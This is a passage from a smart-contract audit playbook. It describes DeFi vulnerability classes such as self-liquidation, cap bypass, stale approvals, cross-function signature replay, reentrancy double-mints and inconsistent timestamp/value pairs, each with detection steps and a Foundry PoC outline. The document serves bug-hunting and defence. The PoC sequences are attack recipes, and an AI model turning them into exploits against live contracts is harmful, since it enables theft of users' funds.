- **Where / trigger:** Any lending protocol with: liquidation discounts (liquidation is profitable for liquidators), health-score-gated functions, or collateral/debt that can be separately modified. Specific patterns: `donateToReserves`, `burnCollateral`, `slash`, `writeDown`, `emergencyWithdraw`. Also: vaults with "total loss" backstops that pay out from reserves.
- **Edge angle:** Auditors are trained to ask "can an attacker harm OTHER users." They rarely ask "can an attacker deliberately harm themselves to trigger a system behavior profitable to them via a third-party effect." The Euler exploit required an attacker to voluntarily burn their own collateral — the last thing traditional auditors model. The Abracadabra March 2025 exploit ($12.9M) was similar: a failed GMX deposit left ghost collateral, enabling self-liquidation that erased debt while keeping ghost assets.
- **Detection steps:**
  1. Enumerate all functions that decrease a user's collateral without also decreasing their debt: `donate`, `reserve`, `burn`, `slash`, `seize`.
  2. For each: what happens to `healthScore(user)` after calling it? If it can drop below 1.0 while debt > 0, it's a candidate.
  3. Check: does the protocol's liquidation mechanism allow the underwater user to be their own liquidator (or have a colluding liquidator)? If so, the discount is extractable.
  4. Check: does the protocol pay out reserves or insurance funds to underwater accounts?
  5. Model the chain: reduce collateral → trigger liquidation → extract discount → net profit vs. reduced collateral?
- **RUN-IT (PoC):** Foundry fork test: `vm.startPrank(attacker)` → `deposit(1000 ETH)` → `borrow(750 ETH worth of DAI)` (75% LTV, just under max) → call `donateToReserves(200 ETH equiv of eToken)` → `assert(healthScore(attacker) < 1e18)` → `vm.startPrank(liquidator)` (colluding address) → `liquidate(attacker, discount=20%)` → assert `profit = discountReceived - collateralBurned > 0`. Flash loan can fund initial deposit.

---

### E2.6 — Cross-Module Collateral-Debt-Supply Triad Invariant

- **Finds:** Cases where protocol invariants that span two or more modules are broken by interactions that each module handles "correctly" in isolation — but the composition is unsafe.
- **Where / trigger:** Any protocol with: (a) a vault/strategy AND a lending market, (b) a collateral token AND a debt token updated by separate functions, (c) cross-contract `transferFrom` that affects balances on both sides but only one side is auth-checked. Patterns: `strategy.withdraw()` + `vault.totalAssets()` desync; `collateralManager.seize()` not paired with `debtManager.writeDown()`.
- **Edge angle:** Auditors review modules in isolation. The composition invariants (total collateral across all vaults == total debt that can be backed; strategy.totalAssets() == vault.totalAssets()) are rarely spelled out, much less tested. Abracadabra 2025: GMX strategy failed → ghost collateral remained → borrow against it → drain.
- **Detection steps:**
  1. Draw the collateral-debt-supply dependency graph: which values depend on which?
  2. For each arrow in the graph: identify the function that updates the upstream value AND verify it also triggers the downstream update (or that the downstream reads through to the upstream live).
  3. If any arrow uses a cached/stored value: ask "can the upstream value change without the downstream being notified?"
  4. Write out the triad invariant: `vault.totalAssets() == strategy.totalAssets()`, `protocol.collateral[user] == collateralToken.balanceOf(user)`, `protocol.totalDebt == sum(protocol.userDebt[])`.
  5. Identify all functions that modify any node without touching all dependent nodes.
- **RUN-IT (PoC):** Foundry fork test establishing the invariant then breaking it: `invariant_totalCollateralEqualsDebt()` handler calls every permutation of `deposit, withdraw, borrow, repay, liquidate, strategyHarvest` and after each asserts `vault.totalAssets() == strategy.totalAssets()`. Alternatively: force the strategy to lose funds via `vm.store` to patch the strategy's `totalDeposited` without patching `vault.totalAssets`, then attempt `borrow(maxAmount)` and assert it reverts — if it doesn't, the invariant is broken.

---

### E2.7 — Bypassable Cap / Limit via Alternative Entry Path

- **Finds:** Protocol-level limits (borrow caps, mint caps, rate limits, supply ceilings) enforced on one entry path but skippable via an alternative entry path that the developer didn't realize also reached the same underlying operation.
- **Where / trigger:** Any protocol with `MAX_SUPPLY`, `borrowCap`, `mintCap`, `MAX_PER_USER`, `dailyLimit` enforced in one function. Trigger: existence of more than one public/external function that ultimately mints, transfers, or modifies the capped variable. Common patterns: `mint()` checked but `mintWithPermit()` unchecked; `borrow()` checked but `borrowBehalf()` unchecked; `redeem()` capped but `redeemUnderlying()` uncapped; `deposit()` limited but `depositBySig()` not.
- **Edge angle:** Devs think of their cap as "enforced in the main function." They add alternative entry points for UX reasons (gasless sigs, batching, relayers) and forget to add the cap check. Traditional auditors read `borrow()` and see the cap. They don't enumerate every function that calls `_borrow()` internally and check each for the cap. Sweep: `grep -rn "_borrow\|_mint\|_transfer" src/ --include="*.sol"` then check every CALLER.
- **Detection steps:**
  1. Identify all caps/limits as constants or storage variables: `grep -n "MAX\|Cap\|Limit\|max\|cap\|limit" src/ --include="*.sol"`.
  2. For each limit: find the check (`require(totalMinted + amount <= cap)`). Note which function contains it.
  3. `grep -rn "<the-internal-function-name>" src/` to find all callers of the internal function that does the actual state change.
  4. For each caller that is public/external: verify the limit check is present or the caller calls the checked function.
  5. Also check: does the limit apply after an operation that could be sandwiched (e.g., limit checked at tx start, value changes before tx end)?
- **RUN-IT (PoC):** Foundry fork test: call `deposit()` up to cap → assert `depositBySig()` with a relayer still succeeds and mints tokens past the cap → assert `totalSupply > cap`. Alternatively: loop `mintWithPermit()` 1000× and assert `totalMinted > MAX_SUPPLY` at the end.

---

### E2.8 — README / Sherlock-Style Invariant Harvesting

- **Finds:** Findings grounded in documented invariants that the code violates — a format with very high judge acceptance rate on competitive platforms.
- **Where / trigger:** Any contest README with phrases: "X will always", "Y is guaranteed", "Z cannot", "invariant: A == B", "the protocol ensures", "admin can only". Also: `@invariant` tags in NatSpec, DESIGN.md, ARCHITECTURE.md.
- **Edge angle:** Sherlock's judging guidelines explicitly state: "If a documented invariant is broken by the code, it is a valid MEDIUM even if the judge cannot find direct harm — because the spec itself defines what harm means." This is a structural free-finding: the developer told you what the spec is, and you just need to find where the code contradicts it. Other wardens look for exploits; you look for broken contracts.
- **Detection steps:**
  1. Read the ENTIRE README, not just the intro. Extract every sentence making a promise, guarantee, or invariant claim. Use `grep -n "always\|never\|guaranteed\|invariant\|cannot\|must\|will\|ensures\|only" README.md`.
  2. For each claim: identify the invariant in code terms. E.g., "admin can only call XYZ once" → `adminCallCount[XYZ] <= 1`.
  3. Write a Foundry test for each claim. If the test can falsify the claim, file it.
  4. Sherlock-specific: README > code comments > acknowledged statements. If README says X is guaranteed and code allows ¬X, file regardless of whether you can construct a direct harm path.
  5. For Immunefi: require documented + direct harm path (victim ≠ attacker, real loss).
- **RUN-IT (PoC):** Foundry fork test that directly falsifies the README claim. E.g., `test_adminCanOnlyCallOnce()`: call the restricted function twice in the same test with `vm.startPrank(admin)`, assert the second call reverts — if it doesn't, the README invariant is broken.

---

### E2.9 — Doc-Source Harvesting: Prior-Audit Known-Issues, Official Docs Site, Test-Suite-as-Spec

> **Relationship to E2.0 Step 1:** E2.9 is the dedicated deep-dive for the three source classes named in E2.0 Step 1 — prior-audit reports, official docs site, and test suite. Treat E2.9 as the *implementation* of E2.0 Step 1 for these three sources: it adds TVL-change re-read on acknowledged risks, full-site scraping depth for GitBook/Notion, and adversarial boundary-probe analysis of test assertions that E2.0's overview cannot include. Do NOT run E2.0 Step 1 and E2.9 as separate passes — run E2.9 once and it covers those three sources. The remaining E2.0 Step 1 sources (whitepaper/tokenomics PDF, NatSpec, README/ARCHITECTURE, TODO/FIXME markers, governance forum) are handled by E2.2, E2.3, E2.8, and E2.0's own detection-step greps.

- **Finds:** Logic flaws that arise from (a) risks the team explicitly acknowledged as acceptable but which are actually exploitable; (b) behavioral guarantees written in the official docs site / GitBook / Notion that the code violates; (c) edge cases that fall just outside the boundary of a tested rule — the un-tested edge of every test assertion is a candidate finding.
- **Where / trigger:** Any protocol that has prior audit reports (Code4rena, Sherlock, Spearbit, Certik, etc.), an official documentation site, or a non-trivial test suite. Trigger: prior-audit "won't fix / acknowledged / low severity" entries; GitBook pages describing token mechanics, fee structures, or invariants; test functions with hard-coded boundary values.
- **Edge angle:** Three overlooked source classes that most hunters never harvest:
  - **Prior-audit known-issue lists:** Teams frequently mark findings as "acknowledged, risk accepted" — but risk assessment changes over time (TVL grows, composability increases, governance changes). A "low severity at $1M TVL" can be CRITICAL at $100M TVL. The team's own characterization of a risk is a roadmap to where they believe no one can exploit them — check adversarially.
  - **Official docs site / GitBook / Notion spec:** The canonical user-facing specification is almost never the README. GitBook pages describe "how it works" to end users; when the code diverges from that description, integrators and users are harmed. These pages are usually longer, more precise, and more behaviorally specific than README. Fetch every URL in the README and audit-scope page; scrape the full docs site.
  - **Test suite as spec:** Every `assertEq`, `assertGt`, `assertTrue` in the test suite encodes a behavioral invariant the developer believed. The un-tested edge is: (i) what happens at exactly `boundary - 1` when tests use `boundary`? (ii) what happens in the combination of two independently-tested behaviors? (iii) what state is assumed at test start that an adversary can violate before calling?
- **Detection steps:**
  1. **Prior-audit sweep:** Find all prior audit reports (README `audits/` dir, Immunefi security page, Code4rena contest page, Sherlock contest history). For each finding marked "acknowledged / known-issue / won't-fix / low": re-read it adversarially. Has TVL grown since? Has composability changed (new integrators)? Has the governance/admin assumption changed? Does a NEW function added post-audit interact with the acknowledged gap? Any "yes" → re-open as candidate.
  2. **Official docs site sweep:** Enumerate every URL linked from README and the Immunefi/HackenProof scope page. For each page: extract behavioral claims (same technique as E2.8 but applied to docs.protocol.xyz). `grep "always\|never\|guaranteed\|will\|cannot\|invariant\|exactly\|only"` on scraped text. Cross-check each claim against code.
  3. **Test-suite-as-spec sweep:** `grep -rn "assertEq\|assertGt\|assertLt\|assertTrue\|assertFalse\|vm.expectRevert" test/ --include="*.sol" --include="*.t.sol"`. For each assertion: (a) identify the boundary value or condition being tested; (b) ask what happens at `boundary ± 1` or when a pre-condition assumed by the test is adversarially violated; (c) ask what combination of two independently-passing tests creates an unsafe composed state.
  4. **TODO/FIXME markers:** `grep -rn "TODO\|FIXME\|HACK\|@audit\|NOTE: " src/ --include="*.sol"`. Each developer flag is a signal of un-resolved doubt — treat as a finding candidate and read the surrounding code.
- **RUN-IT (PoC):** For prior-audit known-issue re-opens: Foundry fork test at current block (not historical) demonstrating the acknowledged risk is now exploitable at current TVL/composability. For docs-site claim violations: same as E2.8 — falsify the claim in a fork test. For test-suite edge probing: write a test that calls the function at `boundary ± 1` or in the adversarial composition, assert the behavioral invariant that the original test implies — if it fails, the edge is the finding.

---

## E3 — Inconsistent-State / Partial-Update / Atomicity Violations

**Context:** arXiv 2508.06192 (Li et al., ACM TOSEM) analyzed 116 High-Risk Code4rena findings from 352 DeFi projects (April 2021 – October 2024). Inconsistent state update bugs = **18.1% of all C4 High-Risk findings**. Root causes: Dynamic Dependent Update Omission / DDUO (47.41%), **Incorrect Logic Update / ILU (34.48%)**, Variable Omission / VO (10.34%), Initialization/Re-init Omission / IIO (7.76%). ~60% of fixes are a single added line. Exploitation: 56% via numerical calculation errors amplified by stale state; 23% via repeated transactions on still-stale state; 13% via interim-state window exploitation. [arXiv 2508.06192](https://arxiv.org/abs/2508.06192) | [SAILFISH IEEE S&P](https://arxiv.org/pdf/2104.08638)

> **⚠ FLOOR, not ceiling.** Before the children below, run BOTH twin generators for THIS target: **E3.1** (co-update completeness sweep — general method for the omission/completeness class, DDUO at 47.41%) and **E3.10** (incorrect logic update — general method for the correctness/direction class, ILU at 34.48%). Neither subsumes the other: E3.1 catches variables that are NOT updated (the co-update is missing); E3.10 catches variables that ARE updated but in the wrong direction, wrong magnitude, or wrong sign — a bug that is invisible to E3.1's sweep because the variable IS written. Run both generators before pattern-matching the named children. The children E3.2–E3.9 are famous INSTANCES of the taxonomy classes; the arXiv 2508.06192 taxonomy is a 116-finding sample from one platform, not the universe. Dropped surface not covered by any child: partial array/loop update (early-break leaves elements stale), writes-then-revert-logic (prior external call already had effect), event-vs-state divergence (integrator harm), cache/snapshot-not-invalidated (general form beyond E3.1/E3.7), mapping-not-deleted-on-close, pause/emergency-not-checked-on-all-paths, interim-state-window between request/claim. A clean child list ≠ a clean method; keep hunting variants not listed here.

---

### E3.1 — Universal Co-Update Completeness Sweep (Dynamic Dependent Update Omission — #1 class at 47.41%)

**This child is the GENERAL METHOD for the E3 omission/completeness class (DDUO — 47.41%) — not a single exploit pattern. Apply it to every state-mutating function in scope before pattern-matching the named children below. For the correctness/direction class (ILU — 34.48%), run E3.10 as the paired twin generator: E3.10 catches bugs this sweep cannot see (the variable IS updated, but in the wrong direction or by the wrong magnitude).**

- **Finds:** Any case where function F updates variable A but omits update to B, and a downstream calculation reads both A (fresh) and B (stale), creating an exploitable arithmetic gap. Covers the full DDUO class: oracle/price variable pairs, interest index pairs, balance/share pairs, reward accumulator pairs, timestamp/value pairs, and any other semantically-linked state variables the protocol requires to move together.
- **The general method:**
  1. For EVERY state-mutating function: list every state variable it writes.
  2. For each written variable V: identify ALL other state variables that are semantically linked to V — variables that track the same underlying metric at different time windows, different granularities, different user-level rollups, or different abstraction layers. These are the "must co-update" set.
  3. For each member of the co-update set: verify the function ALSO writes it (or that the member reads through to V live rather than using a cached copy).
  4. For any missing write: trace data-flow downstream — does any calculation read the missing variable alongside V? If yes, the gap is exploitable: the stale variable creates a discrepancy the attacker can arbitrage.
  5. This sweep is exhaustive by construction — it does not depend on recognizing an exploit pattern. Apply it function by function across the entire codebase.
- **Where / trigger:** All state-mutating functions. Highest-yield function shapes: oracle update functions that update `currentPrice` but not `previousPrices[]`; interest accrual that updates `borrowIndex` but not `supplyIndex`; balance changes that update `totalAssets` but not `totalShares`; reward distribution that updates `rewardPerToken` but not `userRewardPerTokenPaid[user]`; rate/cap capping logic that updates value but resets timestamp to "now" inconsistently (see E3.7 for the timestamp-specific pattern). Look for: arrays alongside scalars tracking the same metric, `previous*` alongside `current*`, `*Stored` alongside `*Checkpoint`.
- **Edge angle:** The update that IS present looks correct in isolation. The missing update is invisible unless you enumerate ALL variables that SHOULD change together and check which ones actually do. This is why competition is thin: most hunters read what the code DOES, not what it OMITS. The VADER Protocol finding (C4 2021-12) is a worked example: `_updateVaderPrice()` updated `nativeTokenPriceAverage` but not `previousPrices[]`. Auditors read the update and thought it was complete. The stale `previousPrices` fed `currentLiquidityEvaluation` which enabled cheap buys. VADER is an exemplar, NOT a template to pattern-match — the general method applies to all variable pairs.
- **Detection steps:**
  1. Find all functions that update a state variable whose name contains `price`, `rate`, `index`, `avg`, `average`, `checkpoint`, `stored`, `current`, `previous`, `snapshot`.
  2. For each such variable V: identify ALL OTHER state variables that are semantically linked to V (track the same underlying metric at different time windows, different granularities, or different user-level rollups).
  3. Read the body of every function that writes V: does it ALSO write all semantically linked variables?
  4. For any missing write: trace data-flow downstream — does any calculation read the missing variable alongside V? If yes, the gap is exploitable: stale variable creates a discrepancy the attacker can arbitrage.
  5. `grep -n "previousPrices\|previous\|Stored\|Checkpoint\|lastUpdate" src/ --include="*.sol"` to enumerate candidates.
  6. After completing the mechanical sweep of all functions, also run the named-pattern checks for the highest-value DDUO shapes (E3.7 for timestamp/value pairs; E3.3 for commandId/nonce markers; E3.8 for health-check-before-debt-write).
- **RUN-IT (PoC):** Foundry fork test applying the general method: after every state-mutating handler call, assert ALL semantically-linked variables are consistent — e.g., `invariant_linkedVarCoherence()`. For the VADER-style exemplar: `test_stalePriceExploit()` — (1) take a large swap to move `currentPrice` far from `previousPrices` average; (2) call `_updateVaderPrice()` — assert `nativeTokenPriceAverage` changes but `previousPrices[lastIndex]` is unchanged; (3) call `getLiquidityEvaluation()` which reads `previousPrices` — assert it returns a value inconsistent with `nativeTokenPriceAverage`; (4) buy tokens at the advantaged rate; assert profit > 0. The `previousPrices` staleness is the proof; the profit is the impact. For other target-specific co-update pairs: adapt the pattern to the specific variable pair identified by the general sweep.

---

### E3.2 — Permission / Approval Revocation Omission After Transfer

- **Finds:** ERC-721 / ERC-1155 / custom approval systems where a transfer function clears the token/position but does not revoke a previously granted approval — enabling the previously-approved address to re-claim the asset after transfer.
- **Where / trigger:** Any ERC-721 fork or custom position-token system. Pattern: `_transfer()` moves token ownership but `getApproved[tokenId] = address(0)` is missing. Also: custom position systems where `approve()` stores approvals separately from ownership, and `_updateOwner()` updates ownership without clearing approvals. Look for: functions named `transfer*`, `move*`, `migrate*`, `rebalance*` that modify ownership state without searching for an approval-clearing line.
- **Edge angle:** ERC-721 standard REQUIRES approval clearing on transfer (EIP-721: "When a Transfer event is emitted, this also indicates that the approved address for that NFT (if any) is reset to none"). Many forks omit this. Superposition (C4 2024-08): `_transfer()` in `transferPositionEEC7A3CD()` moved ownership but the `getApproved[_tokenId] = address(0)` line was absent. Previous approval remained valid. Attacker approves themselves → waits for original owner to sell → uses stale approval to steal. A static ERC conformance check WILL flag missing approval-clear — but auditors skip this check on custom position systems that aren't labeled ERC-721.
- **Detection steps:**
  1. Find all transfer functions (external + internal): `grep -n "function.*transfer\|function.*Transfer\|function.*move\|function.*migrate" src/ --include="*.sol"`.
  2. For each transfer function: check if the body contains an approval-clearing line (`approved[id] = address(0)` or equivalent).
  3. Also check: the function that grants approvals — does the grant have an expiry or is it permanent until explicitly revoked?
  4. For custom (non-ERC-721) position systems: find the struct/mapping that stores "who is approved to act on this position" and verify it's cleared when the position changes hands.
  5. `slither --print erc-conformance` as a quick first pass; then manually verify any hit.
- **RUN-IT (PoC):** Foundry fork test: deploy token, mint tokenId=1 to Alice; Alice calls `approve(attacker, 1)`; Alice transfers tokenId=1 to Bob; call `getApproved(1)` — assert it returns attacker (proving the stale approval); `vm.startPrank(attacker)` call `transferFrom(Bob, attacker, 1)` — assert it succeeds and assert `ownerOf(1) == attacker`. The double transfer (from Alice→Bob→attacker via stale approval) is the exploit.

---

### E3.3 — CEI Order Violation: commandId / Nonce Set After External Call

- **Finds:** Cross-chain message systems where the "message processed" marker is set AFTER an external call, not before — enabling reentrancy or front-running to process the same message twice (double-spend).
- **Where / trigger:** Any bridge, cross-chain token service, or message-passing system. Pattern: function F that (a) performs an external call (token transfer, user callback) at step N, then (b) marks the commandId/nonce/messageId as processed at step N+1. Look for: `_setProcessed(commandId)`, `_markExecuted(nonce)`, `usedNonces[nonce] = true` — if these appear AFTER any external call in the same function body, it's a candidate. Frameworks: Axelar (InterchainTokenService), LayerZero, Wormhole, Chainlink CCIP adapters.
- **Edge angle:** This is a CEI violation, which sounds crowded — but the specific variant (commandId marked after external callback) is in cross-chain contexts that most wardens treat as "too complex to understand." The Axelar H-01 (C4 2023-07) was a solo find. The attack requires a malicious destination contract that knows to re-enter during its `receive()` callback — conceptually simple but not obvious when you're reading cross-chain code in three layers of abstraction.
- **Detection steps:**
  1. Find all functions with a `commandId`, `nonce`, `messageId`, `requestId`, or `transferId` parameter.
  2. For each: build the execution timeline in the function body. Mark where (a) external calls occur and (b) the id is written as "processed/used."
  3. If (b) comes after (a): flag as candidate. The window between (a) and (b) is exploitable.
  4. Ask: can the address called in (a) be attacker-controlled? (If `destinationAddress` is user-supplied, yes.)
  5. Check: is there a reentrancy guard on this function? If not, the attacker's callback can re-enter directly.
  6. Check: even with a reentrancy guard, can the attacker call a DIFFERENT function using the same commandId (since the guard only protects against re-entry, not calling other functions on the same id)?
- **RUN-IT (PoC):** Foundry fork test following Axelar H-01 pattern: (1) deploy `MaliciousDestination` contract with a `receive()` that re-enters `InterchainTokenService::execute(commandId, ...)` or calls `AxelarGateway::execute(commandId)` to claim the message again; (2) set `destinationAddress = address(MaliciousDestination)`; (3) call `expressReceiveTokenWithData(commandId, ..., destinationAddress, ...)`; (4) observe the callback fires → `MaliciousDestination.receive()` runs → re-enters with same `commandId` → second `amount` transferred → (5) assert `tokenBalance(MaliciousDestination) == 2 * amount`.

---

### E3.4 — Missing Operation-Type Field in Shared Signed Struct (Cross-Function Signature Replay)

- **Finds:** Two or more functions that share a signature verification scheme but represent semantically different operations — and the signed struct contains no field distinguishing which operation is authorized. A valid signature for operation A is also accepted by operation B.
- **Where / trigger:** Any system where lenders, operators, or authorized parties sign off-chain messages. Pattern: two functions (`refinanceFull()` and `addNewTranche()`, or `cancelOrder()` and `fillOrder()`, or `withdraw()` and `migrate()`) that both call the same `_checkSignature(RenegotiationOffer memory offer)` on the same struct type. If the struct has no `operationType`, `action`, or `discriminator` field — it's a candidate. Look for: `keccak256(abi.encode(structContents))` where multiple functions use the same encoding scheme.
- **Edge angle:** The signing logic looks correct in each function individually. The bug only appears when you hold both functions side-by-side and notice that nothing distinguishes them at the signature level. Gondi (C4 2024-04, H-17): `refinanceFull()` and `addNewTranche()` both verified `RenegotiationOffer` with no `type` field. Attacker front-ran a `refinanceFull` sig and submitted it as `addNewTranche`, doubling the borrower's debt. Almost never found by static tools.
- **Detection steps:**
  1. Find all functions that call signature verification: `grep -n "ecrecover\|ECDSA.recover\|_checkSignature\|_verifySignature\|checkSig" src/ --include="*.sol"`.
  2. Group by the struct/message type they verify. For each group: list all functions that verify the same struct type.
  3. For any group with ≥2 functions: check whether the struct or the message hash includes a field that uniquely identifies the intended function (action type, function selector, discriminator).
  4. If no such field exists: model the replay. What does function B do with the struct that function A signed? Does function B give the attacker any advantage?
  5. Also check: is there a nonce? A nonce prevents replay of the SAME signature but doesn't prevent cross-function replay unless the nonce is scoped to an operation type.
- **RUN-IT (PoC):** Foundry fork test: (1) have lender sign a `RenegotiationOffer` struct calling `refinanceFull()` (replaces old tranche); (2) before lender broadcasts, call `addNewTranche(lenderSig)` with same sig from attacker address; (3) assert old tranche still exists (not replaced) and new tranche was added; (4) assert `borrower.totalDebt > refinanceFull_expectedDebt`. The stale old tranche PLUS new tranche = double exposure.

---

### E3.5 — Missing Processed-Set / Double-Mint via Reentrancy in Callback

- **Finds:** ERC-721 / ERC-1155 / SFT receivers that mint wrapped tokens in `onERC721Received()` or `onERC1155Received()` callbacks without a `processedIds` guard — enabling reentrancy or duplicate-ID delivery to trigger double-mint.
- **Where / trigger:** Any vault, wrapper, or bridge that implements `IERC721Receiver` or `IERC1155Receiver` and mints on receipt. Pattern: `onERC721Received(... tokenId ...) { _mint(to, tokenId); }` with no `require(!processed[tokenId])` guard. Also: ERC-3525 SFT vaults where an internal SFT value transfer can trigger the callback a second time on the same token ID. Look for contracts implementing `onERC1155Received` or `onERC1155BatchReceived` that mint.
- **Edge angle:** Devs know to protect `onERC721Received` against reentrancy via `nonReentrant`. But ERC-3525 SFTs have two-level callbacks (one on `safeTransferFrom` of the token, one on internal `transferValueFrom`). A non-reentrant guard that only sees the outer function misses the inner callback. The Solv Protocol BRO Vault exploit (~$2.7M) exploited exactly this: the inner SFT value transfer fired `onERC721Received` again on the same ID after the outer callback was "done" but before `processedSFT` was marked.
- **Detection steps:**
  1. Find all `onERC721Received`, `onERC1155Received`, `onERC1155BatchReceived` implementations: `grep -rn "onERC721Received\|onERC1155Received\|onERC1155BatchReceived" src/ --include="*.sol"`.
  2. For each: check whether there is a `mapping(uint256 => bool) processed` (or equivalent) that is set to `true` before any external operation within the callback.
  3. Is there a `nonReentrant` guard? If yes, check whether the guard's scope covers ALL code paths that might call this callback (outer + inner for SFTs).
  4. Can the token's own internal mechanics trigger the callback a second time (ERC-3525 value transfer, ERC-1155 batch with repeated IDs)?
  5. For ERC-1155 batch: verify the batch handler processes each ID only once (no duplicate IDs in the array).
- **RUN-IT (PoC):** Foundry fork test: (1) deploy malicious ERC-3525 SFT; (2) call `safeTransferFrom(attacker, vaultAddress, tokenId)` on the malicious SFT; (3) in the SFT's transfer hook, trigger an internal value transfer that causes `vaultAddress.onERC721Received()` to fire again with the same `tokenId`; (4) assert `vault.wrappedBalance(attacker) == 2 * expectedAmount` (double mint). If the contract has `nonReentrant` only on the outer function: the inner callback path bypasses it.

---

### E3.6 — Re-initialization Using Stale Storage / Missing Struct Reset

- **Finds:** Contracts where calling an initialization function a second time reuses stale storage fields from the previous initialization — enabling an attacker to corrupt internal state to gain an economic advantage or break dispute/liquidation outcomes.
- **Where / trigger:** Any contract with a function named `initialize`, `init*`, `setup`, `reset`, `createProposal`, `initRound` — that stores its result in a struct or mapping — AND where the struct is read from existing storage rather than created fresh. Pattern: `Proposal storage p = proposals[key]; p.amount = msg.value;` where previous fields of `p` (e.g., `p.status`, `p.bond`) are not explicitly cleared.
- **Edge angle:** Developers writing `storage` variable assignments assume the struct starts empty. If the same key was used before (or if an attacker can force key collision), the old fields persist. The Optimism Dispute Resolution bug (C4 2024-07): `initLPP()` used `metaData[uuid]` from existing storage instead of a fresh struct. Attacker called `initLPP()` again after the challenge period, used `setPartOffset()` + `setClaimedSize()` to patch fields, re-added the key via `proposals.push()`, and corrupted dispute outcome processing.
- **Detection steps:**
  1. Find all functions assigning to a `storage` struct: `grep -n ".*storage.*=.*\[" src/ --include="*.sol"`.
  2. For each: check if the key was ever used before (is there a guard like `require(!initialized[key])` or `require(proposal.status == 0)`)?
  3. If no guard: check whether all fields of the struct are explicitly assigned (initialized) in the function body. Any field not assigned keeps its old value.
  4. Check: can the same key be used twice? If yes: what old state persists? Can the persisted old state be exploited?
  5. Check: is the function that clears a proposal/position atomic with the function that allows re-using the same key?
- **RUN-IT (PoC):** Foundry fork test: (1) call `initLPP(uuid)` with legit data; (2) fast-forward past challenge period via `vm.warp`; (3) call `initLPP(uuid)` again; (4) call `setPartOffset(uuid, attackerValue)` to patch the stale field; (5) trigger the dispute resolution that reads the corrupted field; (6) assert the resolution outcome differs from what the legitimate initialization would have produced.

---

### E3.7 — Two Related Timestamps with Inconsistent Semantics (Aave CAPO Pattern)

- **Finds:** State inconsistency where two storage variables that TOGETHER define a rate or progression are updated with incompatible semantics — one reflects "fully consumed period" while the other reflects "partial movement" — causing the system to over- or under-estimate how much time has elapsed, triggering mass false liquidations or allowing excessive growth.
- **Where / trigger:** Any rate-limiting, price-capping, or epoch-based system with two variables: `snapshotTimestamp` (when the snapshot was taken) and `snapshotValue` / `ratio` (what value was snapshotted). Pattern: after a capped update where the value only moves partially, the timestamp is set to `block.timestamp` (as if fully caught up) while the value reflects only partial movement. Look for: `if (delta > cap) { value += cap; timestamp = block.timestamp; }` — the timestamp says "now" but the value says "only moved cap, not delta".
- **Edge angle:** This bug class requires reading the FORMULA that consumes these two variables together and modeling what happens when they're out of phase. Aave CAPO ($27M, March 2026): `snapshotTimestamp` reset to "now" after capping to 3% growth. Formula: `max_allowed = ratio × (1 + cap_per_second × elapsed_since_snapshot)`. With elapsed ≈ 0 (just reset), max_allowed ≈ ratio = 1.194 wstETH/ETH, while true market = 1.228. Every E-Mode wstETH position appeared undercollateralized by 2.85%. 34 accounts liquidated. This pattern is almost invisible unless you read both the update logic AND the formula that consumes the pair.
- **Detection steps:**
  1. Find all pairs of `*timestamp` and `*value`/`*ratio`/`*rate` variables that are updated together: `grep -n "Timestamp\|snapshot\|lastUpdate" src/ --include="*.sol"`.
  2. For each pair: find the update function. Read the conditional update logic — specifically, is there a cap/clamp?
  3. If there is a cap: after capping the value, is the timestamp set to `block.timestamp`? If yes — and the cap causes the value to move LESS than the full delta — the timestamp and value are now semantically inconsistent.
  4. Find the formula that consumes the pair: what does `elapsed_since_timestamp` mean in that formula? Does it assume the value moved proportionally to the elapsed time?
  5. Compute: with the mismatched pair, what does the formula evaluate to? Does it over- or under-state the true value?
- **RUN-IT (PoC):** Foundry fork test at a block just after a CAPO-style price cap triggers: (1) `vm.warp` forward by a 7-day window; (2) trigger the cap (e.g., underlying asset moved 5.85% but cap allows 3%); (3) read `snapshotTimestamp` — assert it equals `block.timestamp`; (4) read `ratio` — assert it reflects only 3% movement; (5) immediately call `getPrice()` — assert it returns `ratio * (1 + cap_per_second * ~0) ≈ ratio` which is LOWER than the true oracle price; (6) submit a position that was healthy at true price — assert `isLiquidatable(position) == true` (false positive liquidation).

---

### E3.8 — Health Check Before New Debt Write (Pre-State Validation on Stale State)

- **Finds:** Lending/minting functions that validate collateral sufficiency BEFORE writing the new debt to storage — creating a loop where each iteration passes the check because the previous iteration's debt hasn't landed yet, enabling unbounded minting.
- **Where / trigger:** Any function that: (a) checks `collateral[user] >= debt[user] + newAmount`, then (b) does external calls or multiple `mint()` operations, then (c) writes `debt[user] += newAmount` at the end. The window between check and write enables stacking. Also: functions that call a health check helper which reads storage, then continue to update storage after.
- **Edge angle:** The Truebit Protocol exploit ($26.4M, January 2026) used this: health check before debt write → infinite minting loop. Each loop iteration passed because the previous iteration's debt hadn't landed in state. The pattern is especially dangerous in protocols with recursive calls or flashloan hooks that re-enter before the debt write. Most auditors see the health check and assume it's protective — they don't ask "when is the debt WRITTEN relative to the check?"
- **Detection steps:**
  1. Find all borrow/mint functions: `grep -n "function.*borrow\|function.*mint\|function.*issue" src/ --include="*.sol"`.
  2. For each: locate (a) the collateral/health check line and (b) the debt-write line (`debt[user] += amount` or `totalBorrows += amount`). Note their order.
  3. If the check comes before the write: check whether any external call occurs BETWEEN check and write. If yes, the attacker's external contract can re-enter during the window.
  4. Even without external calls: check for loops. If the function is called in a batch or itself calls another function that calls it back, the stale state enables stacking.
  5. Write the invariant: after any call to `borrow()`, `debt[user]` must reflect ALL amounts borrowed in this transaction, not just some.
- **RUN-IT (PoC):** Foundry fork test: (1) deploy a `Reentrant` contract with a `receive()` that calls `borrow(amount)` again; (2) set `Reentrant` as both borrower and recipient; (3) call `borrow(amount)` once from outside; (4) inside the borrow function, after health check passes but before debt write, the external transfer to `Reentrant` triggers `receive()` → second borrow; (5) second borrow passes health check (debt not yet written from first call); (6) both borrows complete; (7) assert `totalBorrowed == 2 * amount` but `collateralValuation` only covers 1 × amount.

---

### E3.9 — Multi-Context / Dual-StateDB Overwrite (Cross-EVM-Environment State Clobber)

- **Finds:** EVM-compatible chains with precompile or cross-context execution where a call operates on a forked/cached context, but the "commit" step reads from the original (stale) context — causing the precompile's state changes to be overwritten, enabling asset double-spending.
- **Where / trigger:** Cosmos EVM chains (Nibiru, Evmos, Sei), Substrate EVM pallets (Moonbeam, Astar), any chain where EVM transactions can invoke precompiles that operate cross-module (EVM ↔ bank, EVM ↔ staking). Pattern: precompile modifies `cachedCtx` (or fork context) → outer transaction reads `evmTxCtx` (original) → `statedb.commitCtx` writes stale `evmTxCtx` over `cachedCtx` changes. Result: precompile's changes are lost but the outputs (bank coins, staked tokens) persist.
